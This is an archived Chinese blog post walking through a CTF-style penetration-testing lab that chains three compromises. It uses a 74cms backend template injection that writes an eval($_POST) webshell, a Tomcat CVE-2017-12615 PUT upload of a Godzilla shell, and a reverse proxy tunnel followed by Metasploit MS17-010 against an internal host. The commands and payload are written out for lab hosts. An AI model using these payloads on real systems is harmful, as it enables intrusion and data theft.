---
title: cyber-lab2
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cyber-lab2
published_at: '2026-01-12'
archived_at: '2027-01-02'
category: 04-vuln-research
tags:
- emo
summary: lab2 精简思路\n1 10主机cms先拿shell，然后20主机cve拿shell，发现其有内网，扫到一个30主机，有永恒之蓝，搭建代理后msf直接打就行 74cms后台getshell漏洞-flag1 直接登登不了，扫描一下端口\n1
  fscan.exe -h 192.168.10.10 发现47cms，admi...
license: 版权归原作者所有
content_hash: sha256:79e6cbea0abbdbb9ff14d136aa7dc37080c5759ea53b87a7dd72e0f7c9786aa0
---

> **原文标题**：cyber-lab2
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cyber-lab2>
> **发布日期**：2026-01-12 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# lab2

精简思路

```
10主机cms先拿shell，然后20主机cve拿shell，发现其有内网，扫到一个30主机，有永恒之蓝，搭建代理后msf直接打就行
```

### 74cms后台getshell漏洞-flag1

直接登登不了，扫描一下端口

```
fscan.exe -h 192.168.10.10
```

![image-20260112145311354](./images/01.webp)

发现47cms，admin / admin123456 弱口令登录后台

![image-20260112145358594](./images/02.webp)

发现他的版本，直接搜，找到一个rce的payload打

[74cms v4.2.1 v4.2.129 后台getshell漏洞 - Wiki](<https://l1ubai.github.io/vuldb/Web>安全/74cms/74cms v4.2.1 - v4.2.129-后台getshell漏洞/)

![image-20260112145535313](./images/03.webp)

```
/index.php?m=admin&c=tpl&a=set&tpl_dir=','a',eval($_POST['1']),'
```

保存在了`/Application/Home/Conf/config.php`,连蚁剑直接拿flag

![image-20260112145924881](./images/04.webp)

### tomcat-cve-2017-12615-rce-flag2

发现此机子没内网，那上传fscan扫

![image-20260112150131074](./images/05.png)

```
fscan.exe -h 192.168.10.10/24
```

![image-20260112150805847](./images/06.webp)

发现一个`tomcat-cve-2017-12615-rce`,搜一下直接打，参考下文

<https://l1ubai.github.io/vuldb/Web%E5%AE%89%E5%85%A8/Tomcat/Tomcat%20%E5%90%8E%E5%8F%B0%E9%83%A8%E7%BD%B2war%E6%9C%A8%E9%A9%ACgetshell/>

打直接要进入后台/manager/html，要用户密码，抓包发现用户密码在Authorization，直接爆破，发现爆破不出，有问题啊？

[记一次暴力破解tomcat后台密码（附带python脚本）_tomcat后台登录字典-CSDN博客](https://blog.csdn.net/x319427393/article/details/126210083)

![image-20260112152214768](./images/07.webp)

看别人wp，先用哥斯拉生成一个马，直接put

![image-20260112161245146](./images/08.webp)

哥斯拉直接连

![image-20260112161228948](./images/09.webp)

拿到flag2

![image-20260112161439849](./images/10.webp)

### ms17-010-flag3

主机存在内网

![image-20260112161743388](./images/11.png)

将fscan和windows_x64_agent.exe上传上去，先扫

```
fscan.exe  -h 192.168.20.20/24
```

![image-20260112163111160](./images/12.png)

发现一个ms17-101,先建代理，kaili

```
./linux_x64_admin -l 172.16.233.2:8000 -s 123
```

靶机

```
win_agent.exe -c 172.16.233.2:8000 -s 123 --reconnect 8
```

（这里又卡了一下，又是虚拟机不能访问网址，这次我kali连vpn都没用，**后面发现是路由问题**，这里要注意）

```
sudo openvpn --config cyberstrikelab.com-lab2.ovpn --keepalive 10 60 &
```

```
sudo ip route del 0.0.0.0/1 via 172.16.233.1
sudo ip route del 128.0.0.0/1 via 172.16.233.1
# 2. 添加目标网络路由（最关键的一步！）
sudo ip route add 192.168.10.0/24 via 172.16.233.1 dev tun0
```

然后就是，**这个哥斯拉也要放在虚拟机上执行，因为是kali开的vpn！**，不然代理搭不成！

![image-20260112173835691](./images/13.webp)

```
proxychains4 msfconsole
use auxiliary/admin/smb/ms17_010_command
set RHOSTS 192.168.20.30
set COMMAND type C:\\flag.txt
run
```

![image-20260112174055642](./images/14.webp)
